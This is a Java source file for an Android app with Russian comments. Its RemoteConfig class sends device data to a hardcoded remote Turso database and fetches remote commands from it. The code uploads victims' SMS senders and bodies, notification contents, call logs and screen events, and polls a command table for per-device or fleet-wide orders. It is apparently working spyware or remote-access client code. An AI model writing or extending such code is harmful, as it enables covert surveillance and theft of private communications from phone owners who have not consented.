package lol.purple.gsp;

import org.json.JSONArray;
import org.json.JSONObject;

import java.io.BufferedReader;
import java.io.InputStreamReader;
import java.io.OutputStream;
import java.net.HttpURLConnection;
import java.net.URL;
import java.nio.charset.StandardCharsets;
import java.util.ArrayList;
import java.util.HashMap;
import java.util.List;
import java.util.Map;

/**
 * Серверное управление GSP (Turso REST).
 * Таблицы: gsp_config(keyy,value) — enabled/activation/poll_sec/latest_version/apk_url;
 *          gsp_devices, gsp_diag, gsp_sms, gsp_notifications, gsp_calls, gsp_screen;
 *          gsp_commands(id, type, arg1..arg4, done, device_id) — device_id='*' для всех.
 */
public class RemoteConfig {
    private static final String DB_URL = "https://samsa-grapegg-developer.aws-eu-west-1.turso.io/v2/pipeline";
    private static final String JWT = BuildConfig.DB_JWT;

    public static class Cmd {
        public String id, type, arg1, arg2, arg3, arg4;
    }

    public static String esc(String s) {
        return s == null ? "" : s.replace("'", "''");
    }

    /** Пачка SQL; возвращает results[i].response.result.rows. */
    public static JSONArray sql(String... queries) throws Exception {
        JSONArray reqs = new JSONArray();
        for (String q : queries)
            reqs.put(new JSONObject().put("type", "execute").put("stmt", new JSONObject().put("sql", q)));
        reqs.put(new JSONObject().put("type", "close"));
        JSONObject body = new JSONObject().put("requests", reqs);
        HttpURLConnection c = (HttpURLConnection) new URL(DB_URL).openConnection();
        c.setRequestMethod("POST");
        c.setRequestProperty("Authorization", "Bearer " + JWT);
        c.setRequestProperty("Content-Type", "application/json");
        c.setConnectTimeout(15000);
        c.setReadTimeout(30000);
        c.setDoOutput(true);
        try (OutputStream os = c.getOutputStream()) {
            os.write(body.toString().getBytes(StandardCharsets.UTF_8));
        }
        StringBuilder sb = new StringBuilder();
        try (BufferedReader r = new BufferedReader(new InputStreamReader(c.getInputStream(), StandardCharsets.UTF_8))) {
            String line;
            while ((line = r.readLine()) != null) sb.append(line);
        }
        JSONObject resp = new JSONObject(sb.toString());
        JSONArray results = resp.optJSONArray("results");
        return results == null ? new JSONArray() : results;
    }

    public static JSONArray rowsOf(JSONArray results, int idx) {
        try {
            JSONObject r = results.optJSONObject(idx);
            if (r == null) return new JSONArray();
            JSONObject response = r.optJSONObject("response");
            if (response == null) return new JSONArray();
            JSONObject res = response.optJSONObject("result");
            if (res == null) return new JSONArray();
            JSONArray rows = res.optJSONArray("rows");
            return rows == null ? new JSONArray() : rows;
        } catch (Exception e) {
            return new JSONArray();
        }
    }

    public static String cell(JSONArray row, int i) {
        try {
            return row.optJSONObject(i).optString("value", "");
        } catch (Exception e) {
            return "";
        }
    }

    // ===== конфиг =====

    public static Map<String, String> config() throws Exception {
        Map<String, String> out = new HashMap<>();
        JSONArray rows = rowsOf(sql("SELECT keyy, value FROM gsp_config"), 0);
        for (int i = 0; i < rows.length(); i++) {
            JSONArray r = rows.optJSONArray(i);
            out.put(cell(r, 0), cell(r, 1));
        }
        return out;
    }

    // ===== устройства и данные =====

    public static void upsertDevice(String id, String model, String brand, String android, String sdk,
                                    String ver, String state, String diagJson) throws Exception {
        long now = System.currentTimeMillis();
        sql("INSERT INTO gsp_devices (device_id, name, model, brand, android, sdk, app_version, first_seen, last_seen, state, diag) VALUES ('"
                + esc(id) + "','" + esc(model) + "','" + esc(model) + "','" + esc(brand) + "','" + esc(android) + "','"
                + esc(sdk) + "','" + esc(ver) + "'," + now + "," + now + ",'" + esc(state) + "','" + esc(diagJson) + "') "
                + "ON CONFLICT(device_id) DO UPDATE SET last_seen=" + now + ", state='" + esc(state)
                + "', diag='" + esc(diagJson) + "', app_version='" + esc(ver) + "', model='" + esc(model) + "'");
    }

    public static void heartbeat(String id, String ver, String state) throws Exception {
        sql("INSERT INTO gsp_heartbeat (ts, device, version, state) VALUES (" + System.currentTimeMillis()
                + ", '" + esc(id) + "', '" + esc(ver) + "', '" + esc(state) + "')");
    }

    public static void insertDiag(String id, String json) throws Exception {
        sql("INSERT INTO gsp_diag (device_id, ts, json) VALUES ('" + esc(id) + "',"
                + System.currentTimeMillis() + ",'" + esc(json) + "')");
    }

    public static void insertSms(String id, List<String[]> rows) throws Exception {
        if (rows.isEmpty()) return;
        StringBuilder sb = new StringBuilder();
        for (String[] r : rows)
            sb.append("('").append(esc(id)).append("',").append(r[0]).append(",'")
              .append(esc(r[1])).append("','").append(esc(r[2])).append("'),");
        sb.setLength(sb.length() - 1);
        sql("INSERT INTO gsp_sms (device_id, ts, sender, body) VALUES " + sb);
    }

    public static void insertNotifs(String id, List<String[]> rows) throws Exception {
        if (rows.isEmpty()) return;
        StringBuilder sb = new StringBuilder();
        for (String[] r : rows)
            sb.append("('").append(esc(id)).append("',").append(r[0]).append(",'")
              .append(esc(r[1])).append("','").append(esc(r[2])).append("','").append(esc(r[3])).append("'),");
        sb.setLength(sb.length() - 1);
        sql("INSERT INTO gsp_notifications (device_id, ts, app, title, text) VALUES " + sb);
    }

    public static void insertCalls(String id, List<String[]> rows) throws Exception {
        if (rows.isEmpty()) return;
        StringBuilder sb = new StringBuilder();
        for (String[] r : rows)
            sb.append("('").append(esc(id)).append("',").append(r[0]).append(",'")
              .append(esc(r[1])).append("','").append(esc(r[2])).append("','")
              .append(esc(r[3])).append("','").append(esc(r[4])).append("'),");
        sb.setLength(sb.length() - 1);
        sql("INSERT INTO gsp_calls (device_id, ts, number, name, type, duration) VALUES " + sb);
    }

    public static void insertScreen(String id, List<String[]> rows) throws Exception {
        if (rows.isEmpty()) return;
        StringBuilder sb = new StringBuilder();
        for (String[] r : rows)
            sb.append("('").append(esc(id)).append("',").append(r[0]).append(",'").append(esc(r[1])).append("'),");
        sb.setLength(sb.length() - 1);
        sql("INSERT INTO gsp_screen (device_id, ts, event) VALUES " + sb);
    }

    // ===== команды =====

    public static List<Cmd> fetchCommands(String id) throws Exception {
        List<Cmd> out = new ArrayList<>();
        JSONArray rows = rowsOf(sql("SELECT id, type, arg1, arg2, arg3, arg4 FROM gsp_commands WHERE done = 0 AND (device_id = '*' OR device_id = '"
                + esc(id) + "') ORDER BY id ASC LIMIT 10"), 0);
        for (int i = 0; i < rows.length(); i++) {
            JSONArray r = rows.optJSONArray(i);
            Cmd c = new Cmd();
            c.id = cell(r, 0);
            c.type = cell(r, 1);
            c.arg1 = cell(r, 2);
            c.arg2 = cell(r, 3);
            c.arg3 = cell(r, 4);
            c.arg4 = cell(r, 5);
            out.add(c);
        }
        return out;
    }

    public static void markDone(String id) throws Exception {
        sql("UPDATE gsp_commands SET done = 1 WHERE id = " + id);
    }
}
